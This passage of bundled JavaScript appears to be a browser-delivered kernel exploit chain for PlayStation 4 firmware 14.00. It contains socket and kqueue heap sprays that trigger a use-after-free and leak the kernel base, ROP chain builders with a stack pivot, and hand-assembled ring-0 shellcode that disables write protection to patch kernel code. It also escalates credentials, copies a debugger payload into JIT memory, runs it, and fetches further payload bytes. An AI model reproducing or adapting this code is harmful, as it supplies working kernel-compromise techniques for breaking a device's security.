                    log("DBG-DIAG-PATCH", "offset=" + h16(offset) + " failure_rc=" + stage);
                  case 1:
                    return _context12.a(2);
                }
              }, _loop3);
            });
            _i68 = 0, _diagnostics = diagnostics;
          case 2:
            if (!(_i68 < _diagnostics.length)) {
              _context13.n = 4;
              break;
            }
            return _context13.d(_regeneratorValues(_loop3()), 3);
          case 3:
            _i68++;
            _context13.n = 2;
            break;
          case 4:
            size = 5242880;
            jfd = scn("jitshm_create", 0, size, 7);
            log("DBG-JITFD", "fd=" + jfd + " span=" + size);
            if (jfd < 0) fin("DBG jitshm_create rc=" + jfd + " errno=" + c.errno());
            m = scn64("mmap", 0, size, 7, 1, jfd, 0);
            entry = BigInt(m.hi >>> 0) << BigInt("32") | BigInt(m.lo >>> 0);
            if (entry === BigInt("0xffffffffffffffff") || entry < BigInt("0x10000")) fin("DBG JIT map failed entry=" + h16(entry));
            log("DBG-MAP", "entry=" + h16(entry) + " fd=" + jfd + " span=" + size);
            chunk = allocBuf(8192), check = allocBuf(8192);
            out = new Uint8Array(chunk.ab), got = new Uint8Array(check.ab);
            out.fill(0);
            for (at = 0; at < size; at += 8192) d.copyIn(entry + BigInt(at), chunk, 8192);
            log("DBG-ZERO", "bytes=" + size);
            for (_at3 = 0; _at3 < blob.length; _at3 += 8192) {
              n = Math.min(8192, blob.length - _at3);
              out.fill(0);
              out.set(blob.subarray(_at3, _at3 + n));
              d.copyIn(entry + BigInt(_at3), chunk, n);
              d.copyOut(entry + BigInt(_at3), check, n);
              for (i = 0; i < n; i++) if (got[i] !== out[i]) fin("DBG image copy mismatch at " + (_at3 + i));
            }
            log("DBG-COPY", "bytes=" + blob.length + " diagnostic_image_exact=true");
            if (c.markSync) c.markSync("DBG-DIRECT-BEFORE", "entry=" + h16(entry) + " bytes=" + blob.length);
            rv = c.callAddr(toI642(entry), [toI642(0), toI642(0), toI642(0), toI642(0), toI642(0), toI642(0)]);
            log("DBG-DIRECT-RETURN", "rc=" + rv.i32 + " meaning=" + ({
              0: "installed",
              1: "init_ksdk",
              2: "patch_kernel",
              3: "load_kdebugger",
              4: "load_debugger"
            }[rv.i32] || "other"));
            _context13.n = 5;
            return new Promise(function (resolve) {
              return setTimeout(resolve, 3e3);
            });
          case 5:
            log("DBG-AFTER", "getuid=" + scn("getuid") + " direct_rc=" + rv.i32);
            return _context13.a(2, rv.i32 === 0);
        }
      }, _callee11);
    }));
    return _runPs4Debug.apply(this, arguments);
  }
  function _runKevent(_x6) {
    return _runKevent2.apply(this, arguments);
  }
  function _runKevent2() {
    _runKevent2 = _asyncToGenerator(_regenerator().m(function _callee12(c) {
      var kob, magic, scratch16a, scratch16b, buf32k, buf200, rth, cl, stage3, anchorFd, victimCount, victims, i, _phaseSpray, fds, mr, page, leakKq, res, dAnchor, dVictims, _i69, fd, d, e, f, applyPatch, guardScan, credential, g2;
      return _regenerator().w(function (_context14) {
        while (1) switch (_context14.n) {
          case 0:
            STATE.ctx = c;
            kob = c.params && c.params.get ? c.params.get("kbase") : null;
            if (kob) {
              STATE.kbase = BigInt(kob);
              log("KEVENT-KBASE-OVERRIDE", h16(STATE.kbase));
            } else {
              if (!c.kbase) fin("kbase not provided - run route leak first");
              STATE.kbase = num(c.kbase);
            }
            log("KEVENT-PORT", "kbase=" + h16(STATE.kbase));
            magic = ctx().p.read4(toI642(ctx().libkernelBase)) >>> 0;
            log("NATIVES-PROBE", "elf_magic=0x" + magic.toString(16) + " (0x464c457f=headers-mapped)");
            ensureStubs();
            log("NATIVES", Object.keys(NUM).map(function (k) {
              return k + "=" + NUM[k] + "@0x" + num(ctx().stubAddr.get(NUM[k])).toString(16);
            }).join(" "));
            scratch16a = allocBuf(16), scratch16b = allocBuf(16);
            buf32k = allocBuf(32768);
            buf200 = allocBuf(200);
            rth = allocBuf(512);
            cl = allocBuf(64);
            log("ARENA", "blocks allocated");
            stage3 = !!(c.params && c.params.get && c.params.get("stage3") === "1");
            anchorFd = scn("socket", AF_INET6, SOCK_DGRAM, 0);
            victimCount = 8;
            victims = [];
            for (i = 0; i < victimCount; i++) {
              victims.push(scn("socket", AF_INET, SOCK_STREAM, 0));
            }
            log("VICTIMS", "anchor=" + anchorFd + " victims=" + victims.join(","));
            _phaseSpray = phaseSpray(256), fds = _phaseSpray.fds;
            mr = scn64("mmap", 0, 16384, 3, 4098, -1, 0);
            page = BigInt(mr.hi >>> 0) << BigInt("32") | BigInt(mr.lo >>> 0);
            log("MMAP-ANON", "page=" + h16(page));
            if (page < BigInt("0x10000")) fin("mmap anon failed rv=" + mr.i32 + " errno=" + ctx().errno());
            leakKq = scn("kqueue");
            if (leakKq < 0) fin("leak kqueue");
            res = phase2Leak(leakKq, fds);
            if (!stage3) {
              _context14.n = 10;
              break;
            }
            dAnchor = scn("socket", AF_INET, SOCK_DGRAM, 0);
            if (dAnchor < 3) fin("D anchor socket rc=" + dAnchor);
            dVictims = [];
            for (_i69 = 0; _i69 < 160; _i69++) {
              fd = scn("socket", AF_INET, SOCK_DGRAM, 0);
              if (fd < 3) fin("D victim socket index=" + _i69 + " rc=" + fd);
              dVictims.push(fd);
            }
            log("D-SOCKETS", "anchor=" + dAnchor + " victims=" + dVictims.length + " first=" + dVictims[0] + " last=" + dVictims[dVictims.length - 1]);
            d = stage3Leak(res, leakKq, fds, dAnchor, dVictims);
            if (!(c.params.get("stage4") === "1")) {
              _context14.n = 9;
              break;
            }
            e = stage4Gadget(d);
            if (!(c.params.get("stage5") === "1")) {
              _context14.n = 8;
              break;
            }
            f = stage5Rotate(d, e);
            if (!(c.params.get("stage6") === "1")) {
              _context14.n = 7;
              break;
            }
            applyPatch = c.params.get("stage9") === "1";
            guardScan = applyPatch || c.params.get("stage8") === "1";
            credential = guardScan || c.params.get("stage7") === "1";
            g2 = stage6Bridge(d, f, credential, guardScan, applyPatch);
            if (!(applyPatch && c.params.get("stage10") === "1")) {
              _context14.n = 6;
              break;
            }
            if (!g2.patchResult.applied) fin("L kernel patch verification failed");
            if (!(c.params.get("ps4debug") === "1")) {
              _context14.n = 2;
              break;
            }
            if (!g2.patchResult.debugCompatible) fin("DBG embedded guard mismatch; see DBG-GUARD markers");
            _context14.n = 1;
            return runPs4Debug(c, d);
          case 1:
            return _context14.a(2, _context14.v);
          case 2:
            if (!(c.params.get("mini") === "1")) {
              _context14.n = 4;
              break;
            }
            _context14.n = 3;
            return _runMini(c);
          case 3:
            return _context14.a(2, _context14.v);
          case 4:
            _context14.n = 5;
            return stage10Payload(c, d);
          case 5:
            return _context14.a(2, _context14.v);
          case 6:
            if (applyPatch) fin("K 1400.bin applied=" + g2.patchResult.applied + " attempted=" + g2.patchResult.attempted + " error=" + (g2.patchResult.error || "none") + " uid=" + g2.uidAfter + "; bridge restored");
            if (guardScan) fin("I guard scan stock=" + g2.guards.stock + " patched=" + g2.guards.patched + " odd=" + g2.guards.odd + " error=" + (g2.guards.error || "none") + " uid=" + g2.uidAfter + "; stopping before 1400.bin");
            if (credential) fin("H credential chain complete uid=" + g2.uidBefore + "->" + g2.uidAfter + " marker=" + h16(g2.marker) + "; stopping before executable-page patches");
            fin("G bridge restored slot=" + h16(g2.slot) + " marker=" + h16(g2.marker) + "; stopping before kernel patches");
          case 7:
            fin("F fakeOps installed at " + h16(f.fakeOps) + " slot=" + h16(f.slot) + "; stopping before EV_ADD -23");
          case 8:
            fin("E rotation gadget passed root=" + h16(e.root) + " link=" + h16(e.link) + "; stopping before slot rotation");
          case 9:
            fin("D tree pointer=" + h16(d.tree) + " victim=" + d.victim + "; continuation stops before fakeops rotation");
          case 10:
            log("SLOT", "R_SLOT=" + h16(ka(P[13])) + " R_OPS=" + h16(ka(P[14])));
            fin("stage2 DONE (kva held). Next: one-time EV_ADD -23 + fakeops build (bytecode pc 6760-9200)");
          case 11:
            return _context14.a(2);
        }
      }, _callee12);
    }));
    return _runKevent2.apply(this, arguments);
  }
  var T, P, NUM, IPPROTO_IPV6, IPV6_RTHDR, AF_INET6, SOCK_DGRAM, AF_INET, SOCK_STREAM, RTH_LEN, TPL_LO, TPL_HI, DEV_DCE, OPS_OFF, CANDS, STATE, ARENAS, SCAN_SEEN;
  var init_fb_kevent = __esm({
    "src/fb_kevent.js": function src_fb_keventJs() {
      init_int64();
      init_fb_tables();
      T = FB1400_TABLES;
      P = T.P;
      NUM = {
        read: 3,
        write: 4,
        close: 6,
        open: 5,
        getuid: 24,
        socket: 97,
        socketpair: 135,
        setsockopt: 105,
        getsockopt: 118,
        kqueue: 362,
        kevent: 363,
        mmap: 477,
        munmap: 73,
        jitshm_create: 533
      };
      IPPROTO_IPV6 = 41;
      IPV6_RTHDR = 51;
      AF_INET6 = 28;
      SOCK_DGRAM = 2;
      AF_INET = 2;
      SOCK_STREAM = 1;
      RTH_LEN = 248;
      TPL_LO = 1128481603;
      TPL_HI = 1414812756;
      DEV_DCE = "/dev/dce";
      OPS_OFF = 39002;
      CANDS = [8, 16, 48, 80, 112, 144, 176, 208, 232, 240];
      STATE = {
        ctx: null,
        kbase: BigInt("0"),
        kva: -BigInt("1")
      };
      ARENAS = [];
      SCAN_SEEN = 0;
    }
  });
  var afterglow_exports = {};
  __export(afterglow_exports, {
    probeAfterglow: function probeAfterglow() {
      return _probeAfterglow;
    },
    runAfterglow: function runAfterglow() {
      return _runAfterglow;
    }
  });
  function setFirmware(fw) {
    var f = FIRMWARE[fw];
    if (!f || !PATCH_TABLE[fw] || !BOOTSTRAP_TABLE[fw]) return false;
    K2 = f;
    PADDING = f.padding;
    PATCHES = PATCH_TABLE[fw];
    BOOTSTRAP = BOOTSTRAP_TABLE[fw];
    GH.rvaKmem = f.ghKmem;
    FW_KEY = fw;
    return true;
  }
  function host() {
    if (!STATE2.ctx) throw new Error("afterglow: no host installed");
    return STATE2.ctx;
  }
  function say(fmt) {
    host().mark("AG", fmt);
  }
  function v(low, hi) {
    return new int64(low >>> 0, (hi || 0) >>> 0);
  }
  function plus(a, n) {
    return n < 0 ? a.sub32(-n) : a.add32(n);
  }
  function same(a, b) {
    return !!b && a.low === b.low && a.hi === b.hi;
  }
  function inText(a) {
    return a.hi >= 4294967040 && a.low !== 0;
  }
  function inHeap(a) {
    return a.hi >= 4294901760 && a.hi < 4294967040 && a.low !== 0;
  }
  function text(a) {
    return "0x" + a.toString(16).padStart(16, "0");
  }
  function seedStubs() {
    var c = host();
    var need = new Set();
    for (var k in S) {
      var n = S[k];
      if (!(c.stubAddr && c.stubAddr.has(n)) && !STATE2.stubs[n]) need.add(n);
    }
    if (!need.size) return [];
    var base = c.libkernelBase;
    if (!base) return Array.from(need);
    var limit = c.off && c.off.k_scan_stage1 || 2097152;
    for (var o = 0; o < limit && need.size; o += 16) {
      var q = c.p.read8(base.add32(o));
      if ((q.low & 16777215) !== 12633928 || q.hi >>> 24 !== 73) continue;
      var _n = (q.low >>> 24 | (q.hi & 16777215) << 8) >>> 0;
      if (!need.has(_n)) continue;
      STATE2.stubs[_n] = base.add32(o);
      need.delete(_n);
    }
    return Array.from(need);
  }
  function stubFor(num3) {
    var c = host();
    if (STATE2.stubs[num3]) return STATE2.stubs[num3];
    if (c.stubAddr && c.stubAddr.has(num3)) return c.stubAddr.get(num3);
    return null;
  }
  function sc(num3) {
    var a = Array.prototype.slice.call(arguments, 1);
    var t = stubFor(num3);
    if (!t) throw new Error("afterglow: no libkernel stub for syscall " + num3);
    return host().callAddr(t, a);
  }
  function alloc(size) {
    var c = host();
    var ab = new ArrayBuffer(size);
    var u8 = new Uint8Array(ab);
    var dv = new DataView(ab);
    c.keepAlive.push(ab, u8, dv);
    return {
      ab: ab,
      u8: u8,
      dv: dv,
      at: c.bufAddr(ab)
    };
  }
  function rd4(at) {
    return host().p.read4(at) >>> 0;
  }
  function rd8(at) {
    var r = host().p.read8(at);
    return v(r.low, r.hi);
  }
  function wr1(at, b) {
    host().p.write1(at, b & 255);
  }
  function wr4(at, n) {
    host().p.write4(at, n >>> 0);
  }
  function wr8(at, q) {
    host().p.write8(at, q);
  }
  function rdbuf(at, len) {
    var out = new Uint8Array(len);
    var pr = host().p;
    var i = 0;
    while (i + 8 <= len) {
      var q = pr.read8(plus(at, i));
      var lo = q.low >>> 0,
        hi = q.hi >>> 0;
      for (var k = 0; k < 4; k++) {
        out[i + k] = lo & 255;
        lo = lo >>> 8;
      }
      for (var _k2 = 0; _k2 < 4; _k2++) {
        out[i + 4 + _k2] = hi & 255;
        hi = hi >>> 8;
      }
      i += 8;
    }
    while (i < len) {
      out[i] = pr.read1(plus(at, i)) & 255;
      i++;
    }
    return out;
  }
  function wrbuf(at, bytes) {
    for (var i = 0; i < bytes.length; i++) wr1(plus(at, i), bytes[i]);
  }
  function unhex(s) {
    var out = new Uint8Array(s.length / 2);
    for (var i = 0; i < out.length; i++) out[i] = parseInt(s.substr(i * 2, 2), 16);
    return out;
  }
  function sameBytes3(a, b) {
    if (a.length !== b.length) return false;
    for (var i = 0; i < a.length; i++) if (a[i] !== b[i]) return false;
    return true;
  }
  function pokeAt(buf, off, q) {
    buf.dv.setUint32(off, q.low >>> 0, true);
    buf.dv.setUint32(off + 4, q.hi >>> 0, true);
  }
  function wipe(buf, len) {
    buf.u8.fill(0, 0, len);
  }
  function cstr(s) {
    var b = alloc(s.length + 8);
    for (var i = 0; i < s.length; i++) b.u8[i] = s.charCodeAt(i);
    b.u8[s.length] = 0;
    return b;
  }
  function splitNum(n) {
    return v(n % LOW, Math.floor(n / LOW));
  }
  function asQ(x) {
    return typeof x === "number" ? splitNum(x) : x;
  }
  function codeAt(pageAt, off) {
    return {
      at: plus(pageAt, off),
      n: 0,
      reset: function reset() {
        this.n = 0;
        return this;
      },
      byte: function byte(b) {
        wr1(plus(this.at, this.n), b);
        this.n++;
        return this;
      },
      hex: function hex(s) {
        var b = unhex(s);
        for (var i = 0; i < b.length; i++) this.byte(b[i]);
        return this;
      },
      dw: function dw(n) {
        for (var k = 0; k < 4; k++) this.byte(Math.floor(n / Math.pow(256, k)) % 256);
        return this;
      },
      qw: function qw(q) {
        return this.dw(q.low >>> 0).dw(q.hi >>> 0);
      },
      imm: function imm(bytes) {
        for (var i = 0; i < bytes.length; i++) this.byte(bytes[i]);
        return this;
      }
    };
  }
  function makeChain(buf, gad) {
    return {
      buf: buf,
      base: buf.at,
      n: 0,
      fix: [],
      g: gad,
      slot: function slot(q) {
        pokeAt(this.buf, this.n * 8, asQ(q));
        this.n++;
        return this.n - 1;
      },
      num: function num(n) {
        return this.slot(asQ(n));
      },
      hole: function hole() {
        return this.slot(v(0, 0));
      },
      where: function where(i) {
        return plus(this.base, i * 8);
      },
      gad: function gad(name) {
        return this.slot(this.g[name]);
      },
      point: function point(hole, target) {
        this.fix.push([hole, target]);
      },
      seal: function seal() {
        for (var i = 0; i < this.fix.length; i++) {
          pokeAt(this.buf, this.fix[i][0] * 8, this.where(this.fix[i][1]));
        }
        this.gad("leave");
      },
      rdi: function rdi(n) {
        this.gad("rdi");
        return this.num(n);
      },
      rsi: function rsi(n) {
        this.gad("rsi");
        return this.num(n);
      },
      rdx: function rdx(n) {
        this.gad("rdx");
        return this.num(n);
      },
      follow: function follow(off) {
        var d = off - 8;
        if (d >= 0) {
          this.rdi(d);
          this.gad("add");
        } else {
          this.rdi(-d);
          this.gad("sub");
        }
        this.gad("load8");
      },
      save_rax: function save_rax(at) {
        this.rdi(at);
        this.gad("store");
      },
      load_rax: function load_rax(at) {
        this.rdi(at);
        this.gad("load");
      },
      grab: function grab(dst, len) {
        this.gad("rdi");
        var h = this.hole();
        this.gad("store");
        this.gad("rsi");
        var s = this.hole();
        this.point(h, s);
        this.rdx(len);
        this.rdi(dst);
        this.gad("memcpy");
        return s;
      },
      put: function put(dst, src, len) {
        this.gad("rdi");
        this.slot(dst);
        this.rsi(src);
        this.rdx(len);
        this.gad("memcpy");
      }
    };
  }
  function shooter(gad) {
    var s = {
      g: gad,
      fired: 0,
      sprayed: 0,
      devs: [],
      queues: [],
      sockaddr: alloc(16)
    };
    var bs = [16, 2, 4, 210, 10, 0, 0, 1];
    for (var i = 0; i < bs.length; i++) s.sockaddr.u8[i] = bs[i];
    s.hold = function (path) {
      var fd = sc(S.open, cstr(path).at, 0).i32;
      if (fd >= 0) this.devs.push(fd);
      return fd;
    };
    s.take = function (build, room) {
      this.why = null;
      if (this.hold("/dev/apm") < 0) {
        this.why = "the clone node refused to open, errno " + host().errno();
        return null;
      }
      var unit = -1,
        watched = -1;
      var refused = [];
      for (var u = TUNE.ceiling; u >= 0; u--) {
        if (STATE2.units[u]) continue;
        var fd = this.hold("/dev/apm" + u);
        if (fd >= 0) {
          unit = u;
          watched = fd;
          break;
        }
        if (refused.length < 4) refused.push(u + ":e" + host().errno());
      }
      if (unit < 0) {
        this.why = "no apm unit among 0.." + TUNE.ceiling + " (" + Object.keys(STATE2.units).length + " spent, refusals " + refused.join(" ") + ")";
        return null;
      }
      STATE2.units[unit] = true;
      this.fired++;
      var doomed = sc(S.open, cstr("/dev/apm" + unit).at, 0).i32;
      if (doomed < 0) {
        this.why = "second open of /dev/apm" + unit + " refused, errno " + host().errno();
        return null;
      }
      var q = sc(S.kqueue).i32;
      this.queues.push(q);
      var ev = alloc(32);
      var arm = function arm() {
        ev.dv.setUint32(0, watched >>> 0, true);
        ev.dv.setUint32(4, 0, true);
        ev.dv.setUint16(8, 65535, true);
        ev.dv.setUint16(10, 1, true);
        ev.dv.setUint32(12, 0, true);
        ev.u8.fill(0, 16, 32);
        return sc(S.kevent, q, ev.at, 1, 0, 0, 0).i32;
      };
      var armed = arm();
      if (armed !== 0) {
        this.why = "kevent would not arm on unit " + unit + ", rv=" + armed + " errno " + host().errno();
        return null;
      }
      var rop = alloc(room || 1024);
      var frame = alloc(256);
      wipe(frame, 256);
      var c = makeChain(rop, this.g);
      c.num(0);
      build(c);
      c.seal();
      pokeAt(frame, 56, rop.at);
      var body = alloc(TUNE.object);
      wipe(body, TUNE.object);
      pokeAt(body, 56, this.g.pivot);
      pokeAt(body, 88, frame.at);
      var req = alloc(40);
      req.dv.setUint32(0, 1, true);
      req.dv.setUint32(4, 0, true);
      pokeAt(req, 8, this.sockaddr.at);
      req.dv.setUint32(16, 16, true);
      pokeAt(req, 24, body.at);
      req.dv.setUint32(32, TUNE.object, true);
      var want = TUNE.seed;
      for (var _i18 = 0; _i18 < want; _i18++) {
        if (this.hold("/dev/apm") < 0) break;
        STATE2.clones++;
      }
      var socks = [];
      for (var _i19 = 0; _i19 < TUNE.sprays; _i19++) {
        var _fd4 = sc(S.socket, 2, 2, 0).i32;
        if (_fd4 < 0) break;
        socks.push(_fd4);
      }
      var hh = host();
      var stub = stubFor(S.setsockopt);
      if (STATE2.batch === void 0 && hh.prepareMany && stub) {
        STATE2.batch = 0;
        for (var n = TUNE.sprays; n >= 8; n = Math.floor(n * 3 / 4)) {
          try {
            var probeCalls = [];
            for (var _i20 = 0; _i20 < n; _i20++) probeCalls.push([stub, [0, 17, 128, req.at, 40]]);
            hh.prepareMany(probeCalls);
            STATE2.batch = n;
            break;
          } catch (e) {}
        }
        say("    rop stack takes " + STATE2.batch + " calls per entry");
      }
      var batch = hh.prepareMany && hh.runPrepared && stub ? STATE2.batch || 0 : 0;
      var prepared = [];
      if (batch) {
        var calls = [];
        for (var _i21 = 0; _i21 < socks.length; _i21++) calls.push([stub, [socks[_i21], 17, 128, req.at, 40]]);
        for (var _i22 = 0; _i22 < calls.length; _i22 += batch) {
          prepared.push(hh.prepareMany(calls.slice(_i22, _i22 + batch)));
        }
        hh.runPrepared(hh.prepareMany([[stubFor(S.getuid), []]]));
      }
      var t0 = typeof performance !== "undefined" ? performance.now() : Date.now();
      sc(S.close, doomed);
      if (batch) {
        for (var _i23 = 0; _i23 < prepared.length; _i23++) hh.runPrepared(prepared[_i23]);
      } else {
        for (var _i24 = 0; _i24 < socks.length; _i24++) sc(S.setsockopt, socks[_i24], 17, 128, req.at, 40);
      }
      var t1 = typeof performance !== "undefined" ? performance.now() : Date.now();
      this.window = t1 - t0;
      this.batched = batch;
      for (var _i25 = 0; _i25 < TUNE.spare; _i25++) this.hold("/dev/apm");
      this.sprayed = socks.length;
      var r = arm();
      for (var _i26 = 0; _i26 < socks.length; _i26++) sc(S.close, socks[_i26]);
      say("    window " + this.window.toFixed(2) + " ms for " + socks.length + " setsockopt in " + (this.batched ? prepared.length : socks.length) + " entries");
      return r;
    };
    return s;
  }
  function ran(r) {
    return r !== null && r === -1;
  }
  function qAt(buf, off) {
    return v(buf.dv.getUint32(off, true), buf.dv.getUint32(off + 4, true));
  }
  function openRing0(roomAt) {
    var r = {
      at: roomAt,
      body: codeAt(roomAt, BODY)
    };
    codeAt(roomAt, GATE).hex("4831c0").hex("4989ca").hex("0f05").hex("c3");
    r.begin = function () {
      return this.body.reset();
    };
    r.run = function () {
      this.body.hex("48b8").qw(plus(this.at, FLAG)).hex("c700").dw(SIGIL).hex("31c0").hex("c3");
      wr4(plus(this.at, FLAG), 0);
      host().callAddr(plus(this.at, GATE), [11, plus(this.at, BODY)]);
      return rd4(plus(this.at, FLAG)) >>> 0 === SIGIL >>> 0;
    };
    r.out = function () {
      return rd8(plus(this.at, OUT));
    };
    r.thread = function () {
      this.begin().hex("48ba").qw(plus(this.at, OUT)).hex("48893a");
      return this.run() ? this.out() : null;
    };
    r.base = function () {
      var c = this.begin();
      c.hex("b9").dw(3221225602).hex("0f32");
      c.hex("48c1e220").hex("89c0").hex("4809c2");
      c.hex("48b8").qw(plus(this.at, OUT)).hex("488910");
      return this.run() ? plus(this.out(), -448) : null;
    };
    r.copy = function (dst, src, len, guarded) {
      var c = this.begin();
      if (guarded) c.hex("0f20c0").hex("4825").dw(4294901759).hex("0f22c0");
      c.hex("48bf").qw(dst);
      c.hex("48be").qw(src);
      c.hex("48b9").qw(splitNum(len));
      c.hex("fc").hex("f3a4");
      if (guarded) c.hex("0f20c0").hex("480d").dw(65536).hex("0f22c0");
      return this.run();
    };
    r.apply = function (base, list) {
      var c = this.begin();
      c.hex("48b9").qw(base);
      c.hex("0f20c0").hex("4825").dw(4294901759).hex("0f22c0");
      for (var i = 0; i < list.length; i++) {
        var bytes = unhex(list[i][1]);
        if (bytes.length === 1) c.hex("c681");else if (bytes.length === 2) c.hex("66c781");else c.hex("c781");
        c.dw(list[i][0]).imm(bytes);
      }
      c.hex("0f20c0").hex("480d").dw(65536).hex("0f22c0");
      return this.run();
    };
    r.read = function (at, len) {
      len = len || 8;
      if (!this.copy(plus(this.at, STAGE), at, len, false)) return null;
      return rdbuf(plus(this.at, STAGE), len);
    };
    r.read_v = function (at) {
      var s = this.read(at, 8);
      if (!s) return null;
      var lo = 0,
        hi = 0;
      for (var i = 3; i >= 0; i--) lo = lo * 256 + s[i];
      for (var _i27 = 7; _i27 >= 4; _i27--) hi = hi * 256 + s[_i27];
      return v(lo, hi);
    };
    r.write = function (at, bytes) {
      wrbuf(plus(this.at, STAGE), bytes);
      return this.copy(at, plus(this.at, STAGE), bytes.length, true);
    };
    r.write_v = function (at, q) {
      var b = new Uint8Array(8);
      var lo = q.low >>> 0,
        hi = q.hi >>> 0;
      for (var i = 0; i < 4; i++) {
        b[i] = lo % 256;
        lo = Math.floor(lo / 256);
      }
      for (var _i28 = 4; _i28 < 8; _i28++) {
        b[_i28] = hi % 256;
        hi = Math.floor(hi / 256);
      }
      return this.write(at, b);
    };
    return r;
  }
  function isZero(q) {
    return !q || q.low >>> 0 === 0 && q.hi >>> 0 === 0;
  }
  function findLibByShape() {
    var r = {
      base: null,
      entries: 0,
      big: 0,
      first: [],
      note: null
    };
    MAPS = [];
    var pid = sc(S.getpid).i32;
    var mib = alloc(16);
    mib.dv.setInt32(0, 1, true);
    mib.dv.setInt32(4, 14, true);
    mib.dv.setInt32(8, 32, true);
    mib.dv.setInt32(12, pid, true);
    var len = alloc(8);
    len.dv.setUint32(0, 0, true);
    len.dv.setUint32(4, 0, true);
    var rv = sc(S.sysctl, mib.at, 4, 0, len.at, 0, 0).i32;
    var need = len.dv.getUint32(0, true);
    if (rv !== 0 || !need) {
      r.note = "vmmap sizing rv=" + rv;
      return r;
    }
    var buf = alloc(need + 32768);
    len.dv.setUint32(0, need + 32768, true);
    len.dv.setUint32(4, 0, true);
    rv = sc(S.sysctl, mib.at, 4, buf.at, len.at, 0, 0).i32;
    var used = Math.min(len.dv.getUint32(0, true), buf.u8.length);
    if (rv !== 0 || !used) {
      r.note = "vmmap read rv=" + rv;
      return r;
    }
    var span = HOST.last;
    var cand = [];
    var off = 0;
    while (off + 8 <= used) {
      var size = buf.dv.getInt32(off, true);
      if (size <= 0 || off + size > used) break;
      r.entries++;
      var start = qAt(buf, off + 8),
        stop = qAt(buf, off + 16);
      MAPS.push([start, stop]);
      if (r.first.length < 4) r.first.push(text(start) + "-" + text(stop));
      var bytes = (stop.hi - start.hi) * LOW + (stop.low - start.low);
      if (start.hi > 0 && (start.low & 16383) === 0 && bytes >= span) {
        cand.push(start);
        r.big++;
      }
      off += size;
    }
    var probes = [GADGETS.pivot, GADGETS.memcpy];
    for (var i = 0; i < cand.length; i++) {
      var all = true;
      for (var k = 0; k < probes.length && all; k++) {
        var want = unhex(probes[k][1]);
        if (!sameBytes3(rdbuf(plus(cand[i], probes[k][0]), want.length), want)) all = false;
      }
      if (all) {
        r.base = cand[i];
        return r;
      }
    }
    r.note = "no mapping carries the gadget shape (" + r.big + " of " + r.entries + " long enough)";
    return r;
  }
  function findLib(name) {
    var r = {
      base: null,
      rv: null,
      count: 0,
      seen: [],
      note: null
    };
    var list = alloc(4 * 768),
      count = alloc(8);
    count.dv.setUint32(0, 0, true);
    count.dv.setUint32(4, 0, true);
    r.rv = sc(S.dynlib_get_list, list.at, 768, count.at).i32;
    r.count = count.dv.getUint32(0, true);
    if (r.rv !== 0) {
      r.note = "dynlib_get_list rv=" + r.rv;
      return r;
    }
    if (!r.count) {
      r.note = "the module list came back empty";
      return r;
    }
    var info = alloc(352);
    for (var i = 0; i < r.count; i++) {
      info.u8.fill(0);
      info.dv.setUint32(0, 352, true);
      var rv = sc(S.dynlib_get_info, list.dv.getUint32(i * 4, true), info.at).i32;
      if (rv !== 0) continue;
      var nm = "";
      for (var k = 8; k < 256 && info.u8[k] !== 0; k++) nm += String.fromCharCode(info.u8[k]);
      if (r.seen.length < 6) r.seen.push(nm);
      if (nm === name) {
        var b = qAt(info, 264);
        if (!isZero(b)) {
          r.base = b;
          r.at = "0x108";
          return r;
        }
        var cand = [];
        for (var o = 8; o + 8 <= 352; o += 8) {
          var q = qAt(info, o);
          if (isZero(q)) continue;
          if (q.hi > 64) continue;
          if ((q.low & 16383) !== 0) continue;
          cand.push("+0x" + o.toString(16) + "=" + text(q));
          if (r.base === null) {
            r.base = q;
            r.at = "+0x" + o.toString(16);
          }
        }
        r.note = cand.length ? "base not at +0x108; grid aligned candidates: " + cand.join(" ") : "found " + name + " but no plausible base anywhere in the info struct";
        return r;
      }
    }
    r.note = name + " is not among the " + r.count + " modules";
    return r;
  }
  function pinCore() {
    var mask = alloc(16);
    mask.u8.fill(0);
    var rv = sc(S.cpuset_getaffinity, 3, 1, -1, 16, mask.at).i32;
    if (rv !== 0) return {
      ok: false,
      note: "getaffinity rv=" + rv
    };
    var core = -1,
      allowed = [];
    for (var b = 0; b < 128; b++) {
      if (mask.u8[b >> 3] >> (b & 7) & 1) {
        if (core < 0) core = b;
        allowed.push(b);
      }
    }
    if (core < 0) return {
      ok: false,
      note: "no core in the mask"
    };
    mask.u8.fill(0);
    mask.u8[core >> 3] = 1 << (core & 7);
    rv = sc(S.cpuset_setaffinity, 3, 1, -1, 16, mask.at).i32;
    return {
      ok: rv === 0,
      core: core,
      allowed: allowed.join(","),
      note: "setaffinity rv=" + rv
    };
  }
  function fetchBytes(_x7, _x8) {
    return _fetchBytes.apply(this, arguments);
  }
  function _fetchBytes() {
    _fetchBytes = _asyncToGenerator(_regenerator().m(function _callee13(url, tag) {
      var warm, bust, r, _t29, _t30, _t31, _t32;
      return _regenerator().w(function (_context15) {
        while (1) switch (_context15.p = _context15.n) {
          case 0:
            _context15.p = 0;
            warm = typeof window !== "undefined" ? window.__fbWarmPayload : null;
            if (!(warm && warm.bytes && warm.bytes.length && warm.path === url)) {
              _context15.n = 1;
              break;
            }
            say("[" + tag + "] " + url + " from warm cache, " + warm.bytes.length + " bytes");
            return _context15.a(2, warm.bytes);
          case 1:
            _context15.n = 3;
            break;
          case 2:
            _context15.p = 2;
            _t29 = _context15.v;
          case 3:
            _context15.p = 3;
            bust = url + (url.indexOf("?") === -1 ? "?" : "&") + "_=" + BUILD;
            _context15.n = 4;
            return fetch(bust, {
              cache: "no-store"
            });
          case 4:
            r = _context15.v;
            if (r.ok) {
              _context15.n = 5;
              break;
            }
            say("[" + tag + "] " + url + " HTTP " + r.status);
            return _context15.a(2, null);
          case 5:
            _t30 = Uint8Array;
            _context15.n = 6;
            return r.arrayBuffer();
          case 6:
            _t31 = _context15.v;
            return _context15.a(2, new _t30(_t31));
          case 7:
            _context15.p = 7;
            _t32 = _context15.v;
            say("[" + tag + "] " + url + " unreachable: " + (_t32 && _t32.message));
            return _context15.a(2, null);
        }
      }, _callee13, null, [[3, 7], [0, 2]]);
    }));
    return _fetchBytes.apply(this, arguments);
  }
  function runPatchSet(_x9) {
    return _runPatchSet.apply(this, arguments);
  }
  function _runPatchSet() {
    _runPatchSet = _asyncToGenerator(_regenerator().m(function _callee14(room) {
      var c, pset, fwN, candidates, i, r2, buf, pr, _t33, _t34, _t35, _t36;
      return _regenerator().w(function (_context16) {
        while (1) switch (_context16.p = _context16.n) {
          case 0:
            c = host();
            pset = null;
            _context16.p = 1;
            fwN = FW_KEY.replace(".", "");
